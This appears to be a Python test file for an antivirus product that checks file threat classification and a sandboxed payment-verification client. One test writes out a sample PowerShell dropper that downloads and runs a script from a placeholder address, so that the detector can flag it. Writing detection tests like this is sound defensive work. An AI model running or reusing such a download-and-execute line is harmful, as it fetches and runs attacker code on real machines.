"""
BI Antivirus v1.2.0 - Deep Detection & Payment Verification Sandbox Tests
"""

import datetime
import http.server
import ipaddress
import json
import secrets
import shutil
import ssl
import threading
import unittest
from pathlib import Path

from cryptography import x509
from cryptography.hazmat.primitives import hashes, serialization
from cryptography.hazmat.primitives.asymmetric import rsa
from cryptography.x509.oid import NameOID

from bi_antivirus.config import SCRATCH_DIR
from bi_antivirus.core.detector import ThreatDetector
from bi_antivirus.core.licensing import PaymentVerificationClient, generate_license_key


def _make_https_cert(cert_dir: Path) -> tuple[Path, Path]:
    key = rsa.generate_private_key(public_exponent=65537, key_size=2048)
    subject = issuer = x509.Name([x509.NameAttribute(NameOID.COMMON_NAME, "localhost")])
    now = datetime.datetime.now(datetime.timezone.utc)
    cert = (
        x509.CertificateBuilder()
        .subject_name(subject)
        .issuer_name(issuer)
        .public_key(key.public_key())
        .serial_number(x509.random_serial_number())
        .not_valid_before(now - datetime.timedelta(minutes=5))
        .not_valid_after(now + datetime.timedelta(days=2))
        .add_extension(
            x509.SubjectAlternativeName([x509.DNSName("localhost"), x509.IPAddress(ipaddress.ip_address("127.0.0.1"))]),
            critical=False,
        )
        .sign(key, hashes.SHA256())
    )
    crt = cert_dir / "pay.crt"
    key_p = cert_dir / "pay.key"
    crt.write_bytes(cert.public_bytes(serialization.Encoding.PEM))
    key_p.write_bytes(key.private_bytes(serialization.Encoding.PEM, serialization.PrivateFormat.PKCS8, serialization.NoEncryption()))
    return crt, key_p


class TestV120DeepDetectionAndPayment(unittest.TestCase):

    def setUp(self):
        self.test_dir = SCRATCH_DIR / f"v120_{secrets.token_hex(4)}"
        self.test_dir.mkdir(parents=True, exist_ok=True)
        self.detector = ThreatDetector()

    def tearDown(self):
        shutil.rmtree(self.test_dir, ignore_errors=True)

    def test_01_deep_detection_classification_and_false_positive_guard(self):
        clean_txt = self.test_dir / "notes.txt"
        clean_txt.write_text("Regular user document without any threats.", encoding="utf-8")
        res_clean = self.detector.analyze_file(clean_txt)
        self.assertFalse(res_clean["is_threat"])
        self.assertEqual(res_clean["classification"], "UNKNOWN")

        sys_exe = Path(r"C:\Windows\System32\kernel32.dll")
        if sys_exe.exists():
            res_sys = self.detector.analyze_file(sys_exe)
            self.assertFalse(res_sys["is_threat"])
            self.assertEqual(res_sys["classification"], "VERIFIED")

        mal_script = self.test_dir / "dropper.ps1"
        mal_script.write_text(
            "powershell -enc SQBFAFgA\nInvoke-Expression (New-Object Net.WebClient).DownloadString('http://192.0.2.55/payload.ps1')",
            encoding="utf-8",
        )
        res_mal = self.detector.analyze_file(mal_script)
        self.assertTrue(res_mal["is_threat"])
        self.assertEqual(res_mal["classification"], "MALICIOUS")
        self.assertGreaterEqual(res_mal["confidence"], 70)
        self.assertTrue(any("EmbeddedObfuscatedScript" in e or "RULE_POWERSHELL" in e for e in res_mal["evidence"]))

    def test_02_payment_sandbox_pending_verified_duplicate_and_restore(self):
        unconf = PaymentVerificationClient(endpoint_url="", transactions_path=self.test_dir / "tx_u.json")
        self.assertEqual(unconf.verify_receipt("monthly", "RCPT-1")["status"], "INTEGRATION_READY")

        # Restore with valid signed token
        signed_tok = generate_license_key("PREMIUM")
        if signed_tok.startswith("BI-LIC-V2."):
            rest = unconf.restore_purchase(signed_tok)
            self.assertTrue(rest["verified"])
            self.assertEqual(rest["status"], "RESTORED")

        # Live sandbox server test (pending -> verified -> duplicate protection)
        crt, key_p = _make_https_cert(self.test_dir)
        state = {"calls": 0}

        class PayHandler(http.server.BaseHTTPRequestHandler):
            def log_message(self, *_args):
                pass

            def do_POST(self):
                length = int(self.headers.get("Content-Length", "0"))
                body = json.loads(self.rfile.read(length).decode("utf-8"))
                state["calls"] += 1
                if body["receipt_id"] == "RCPT-PENDING":
                    out = {"verified": False, "status": "PENDING", "message": "Awaiting bank confirmation."}
                elif body["receipt_id"] == "RCPT-OK":
                    out = {"verified": True, "status": "VERIFIED", "license_token": signed_tok, "message": "Verified."}
                else:
                    out = {"verified": False, "status": "FAILED", "message": "Invalid receipt."}
                raw = json.dumps(out).encode("utf-8")
                self.send_response(200)
                self.send_header("Content-Type", "application/json")
                self.send_header("Content-Length", str(len(raw)))
                self.end_headers()
                self.wfile.write(raw)

        httpd = http.server.HTTPServer(("127.0.0.1", 0), PayHandler)
        ctx = ssl.SSLContext(ssl.PROTOCOL_TLS_SERVER)
        ctx.load_cert_chain(str(crt), str(key_p))
        httpd.socket = ctx.wrap_socket(httpd.socket, server_side=True)
        port = httpd.server_address[1]
        t = threading.Thread(target=httpd.serve_forever, daemon=True)
        t.start()

        try:
            import urllib.request
            orig_urlopen = urllib.request.urlopen
            test_ctx = ssl.create_default_context(cafile=str(crt))
            urllib.request.urlopen = lambda req, timeout=10: orig_urlopen(req, context=test_ctx, timeout=timeout)
            try:
                client = PaymentVerificationClient(
                    endpoint_url=f"https://localhost:{port}/verify",
                    transactions_path=self.test_dir / "tx.json",
                )
                r_pend = client.verify_receipt("monthly", "RCPT-PENDING")
                self.assertEqual(r_pend["status"], "PENDING")
                self.assertFalse(r_pend["verified"])

                r_ok = client.verify_receipt("monthly", "RCPT-OK")
                self.assertEqual(r_ok["status"], "VERIFIED")
                self.assertTrue(r_ok["verified"])

                # Duplicate receipt must be blocked locally without re-charging
                r_dup = client.verify_receipt("monthly", "RCPT-OK")
                self.assertEqual(r_dup["status"], "DUPLICATE_TRANSACTION")
                self.assertFalse(r_dup["verified"])
                self.assertEqual(len(client.get_transaction_history()), 2)
            finally:
                urllib.request.urlopen = orig_urlopen
        finally:
            httpd.shutdown()
            httpd.server_close()


if __name__ == "__main__":
    unittest.main()
